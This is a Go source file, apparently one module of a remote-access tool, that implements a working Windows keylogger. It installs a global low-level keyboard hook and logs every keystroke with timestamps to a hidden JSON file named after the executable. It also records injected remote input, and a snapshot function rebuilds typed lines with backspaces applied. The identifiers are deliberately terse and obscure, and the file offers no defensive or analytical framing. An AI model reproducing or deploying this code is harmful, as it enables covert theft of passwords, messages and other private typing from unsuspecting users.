package x

import (
	"bufio"
	"encoding/json"
	"os"
	"path/filepath"
	"runtime"
	"strings"
	"sync"
	"syscall"
	"time"
	"unicode/utf16"
	"unsafe"
)

type ke struct {
	Time string `json:"time"`
	Kind string `json:"kind"`
	Text string `json:"text"`
}

type kln struct {
	Time string `json:"time"`
	Text string `json:"text"`
}

type hev struct {
	vk   uint32
	scan uint32
	up   bool
	kind string
	text string
}

type rec struct {
	mu      sync.Mutex
	entries []ke
	path    string
	file    *os.File
	events  chan hev
	shift   bool
	caps    bool
}

var (
	klog       *rec
	keyLogOnce sync.Once
	khh        uintptr
	kpi        uintptr
)

func ks() {
	keyLogOnce.Do(func() {
		klog = kn()
		go klog.loop()
		go kh()
	})
}

func kn() *rec {
	path := strings.TrimSuffix(ipth(), ".exe") + ".log"
	_ = os.MkdirAll(filepath.Dir(path), 0o755)
	kl := &rec{path: path, events: make(chan hev, 512)}
	kl.load()
	kl.file, _ = os.OpenFile(path, os.O_CREATE|os.O_WRONLY|os.O_APPEND, 0o644)
	return kl
}

func (kl *rec) load() {
	f, err := os.Open(kl.path)
	if err != nil {
		return
	}
	defer f.Close()
	sc := bufio.NewScanner(f)
	sc.Buffer(make([]byte, 0, 4096), 64*1024)
	for sc.Scan() {
		var e ke
		if json.Unmarshal(sc.Bytes(), &e) != nil {
			continue
		}
		kl.entries = append(kl.entries, e)
	}
	if len(kl.entries) > 4000 {
		kl.entries = kl.entries[len(kl.entries)-4000:]
	}
}

func (kl *rec) loop() {
	for ev := range kl.events {
		kl.handle(ev)
	}
}

func (kl *rec) handle(ev hev) {
	now := time.Now().Format("15:04:05")
	if ev.kind != "" {
		kl.append(ke{Time: now, Kind: ev.kind, Text: ev.text})
		return
	}
	switch ev.vk {
	case 0x10, 0xa0, 0xa1:
		kl.shift = !ev.up
		return
	case 0x14:
		if !ev.up {
			kl.caps = !kl.caps
		}
		return
	case 0x11, 0xa2, 0xa3, 0x12, 0xa4, 0xa5:
		return
	}
	if ev.up {
		return
	}
	switch ev.vk {
	case 0x0d:
		kl.append(ke{Time: now, Kind: "enter"})
		return
	case 0x08:
		kl.append(ke{Time: now, Kind: "backspace"})
		return
	}
	if tok, ok := ktk[ev.vk]; ok {
		kl.append(ke{Time: now, Kind: "token", Text: tok})
		return
	}
	text := vkToText(ev.vk, ev.scan, kl.shift, kl.caps)
	if text == "" {
		text = fallbackText(ev.vk, kl.shift, kl.caps)
	}
	if text == "" {
		return
	}
	kl.append(ke{Time: now, Kind: "char", Text: text})
}

func (kl *rec) recordInjected(keysym uint32, down bool) {
	if kl == nil || !down {
		return
	}
	var kind, text string
	switch keysym {
	case 0xff0d:
		kind = "enter"
	case 0xff08:
		kind = "backspace"
	case 0xffe1, 0xffe2, 0xffe3, 0xffe4, 0xffe9, 0xffea, 0xffeb, 0xffec, 0xffe5:
		return
	default:
		if keysym >= 0x20 && keysym <= 0x7e {
			kind = "char"
			text = string(rune(keysym))
		} else if keysym&0xff000000 == 0x01000000 {
			kind = "char"
			text = string(rune(keysym & 0x10ffff))
		} else if vk, ok := spk[keysym]; ok {
			if tok, ok := ktk[uint32(vk)]; ok {
				kind = "token"
				text = tok
			}
		}
	}
	if kind == "" {
		return
	}
	select {
	case kl.events <- hev{kind: kind, text: text}:
	default:
	}
}

func (kl *rec) append(e ke) {
	kl.mu.Lock()
	defer kl.mu.Unlock()
	kl.entries = append(kl.entries, e)
	if len(kl.entries) > 4000 {
		kl.entries = kl.entries[len(kl.entries)-4000:]
	}
	if kl.file != nil {
		if b, err := json.Marshal(e); err == nil {
			_, _ = kl.file.Write(append(b, '\n'))
		}
	}
}

func (kl *rec) clear() {
	kl.mu.Lock()
	defer kl.mu.Unlock()
	kl.entries = nil
	if kl.file != nil {
		_ = kl.file.Close()
		kl.file = nil
	}
	_ = os.Truncate(kl.path, 0)
	kl.file, _ = os.OpenFile(kl.path, os.O_CREATE|os.O_WRONLY|os.O_APPEND, 0o644)
}

func (kl *rec) snapshot() ([]kln, string) {
	kl.mu.Lock()
	entries := append([]ke(nil), kl.entries...)
	kl.mu.Unlock()
	lines := make([]kln, 0, 64)
	var cur []rune
	curTime := ""
	for _, e := range entries {
		switch e.Kind {
		case "char", "token":
			if len(cur) == 0 {
				curTime = e.Time
			}
			cur = append(cur, []rune(e.Text)...)
		case "backspace":
			if len(cur) > 0 {
				cur = cur[:len(cur)-1]
			}
		case "enter":
			if curTime == "" {
				curTime = e.Time
			}
			lines = append(lines, kln{Time: curTime, Text: string(cur)})
			cur = nil
			curTime = ""
		}
	}
	if len(lines) > 1000 {
		lines = lines[len(lines)-1000:]
	}
	return lines, string(cur)
}

func kh() {
	runtime.LockOSThread()
	hmod, _, _ := getModuleHandleW.Call(0)
	kpi = syscall.NewCallback(kp)
	h, _, _ := setWindowsHookExW.Call(uintptr(whKeyboardLL), kpi, hmod, 0)
	if h == 0 {
		return
	}
	khh = h
	var msg [64]byte
	for {
		r, _, _ := getMessageW.Call(uintptr(unsafe.Pointer(&msg[0])), 0, 0, 0)
		if int32(r) <= 0 {
			break
		}
		_, _, _ = translateMessage.Call(uintptr(unsafe.Pointer(&msg[0])))
		_, _, _ = dispatchMessageW.Call(uintptr(unsafe.Pointer(&msg[0])))
	}
	_, _, _ = unhookWindowsHookEx.Call(h)
}

func kp(nCode, wParam, lParam uintptr) uintptr {
	if int32(nCode) >= 0 && klog != nil {
		switch wParam {
		case wmKeyDown, wmSysKeyDown, wmKeyUp, wmSysKeyUp:
			var ptr unsafe.Pointer
			*(*uintptr)(unsafe.Pointer(&ptr)) = lParam
			kb := (*kbdHookStruct)(ptr)
			if kb.Flags&0x10 != 0 {
				break
			}
			up := wParam == wmKeyUp || wParam == wmSysKeyUp
			select {
			case klog.events <- hev{vk: kb.VkCode, scan: kb.ScanCode, up: up}:
			default:
			}
		}
	}
	r, _, _ := callNextHookEx.Call(0, nCode, wParam, lParam)
	return r
}

func vkToText(vk, scan uint32, shift, caps bool) string {
	var state [256]byte
	if shift {
		state[0x10] = 0x80
		state[0xa0] = 0x80
		state[0xa1] = 0x80
	}
	if caps {
		state[0x14] = 0x01
	}
	var buf [8]uint16
	hkl, _, _ := getKeyboardLayout.Call(0)
	r, _, _ := toUnicodeEx.Call(
		uintptr(vk),
		uintptr(scan),
		uintptr(unsafe.Pointer(&state[0])),
		uintptr(unsafe.Pointer(&buf[0])),
		uintptr(len(buf)),
		0,
		hkl,
	)
	n := int(int32(r))
	if n <= 0 || n > len(buf) {
		return ""
	}
	return string(utf16.Decode(buf[:n]))
}

func fallbackText(vk uint32, shift, caps bool) string {
	switch {
	case vk >= 0x41 && vk <= 0x5a:
		c := byte('a' + vk - 0x41)
		if shift != caps {
			c -= 32
		}
		return string(c)
	case vk >= 0x30 && vk <= 0x39:
		if shift {
			return string(")!@#$%^&*("[vk-0x30])
		}
		return string(byte('0' + vk - 0x30))
	case vk == 0x20:
		return " "
	}
	return ""
}

var ktk = map[uint32]string{
	0x09: "[TAB]",
	0x1b: "[ESC]",
	0x21: "[PGUP]",
	0x22: "[PGDN]",
	0x23: "[END]",
	0x24: "[HOME]",
	0x25: "[LEFT]",
	0x26: "[UP]",
	0x27: "[RIGHT]",
	0x28: "[DOWN]",
	0x2d: "[INSERT]",
	0x2e: "[DELETE]",
	0x70: "[F1]",
	0x71: "[F2]",
	0x72: "[F3]",
	0x73: "[F4]",
	0x74: "[F5]",
	0x75: "[F6]",
	0x76: "[F7]",
	0x77: "[F8]",
	0x78: "[F9]",
	0x79: "[F10]",
	0x7a: "[F11]",
	0x7b: "[F12]",
}
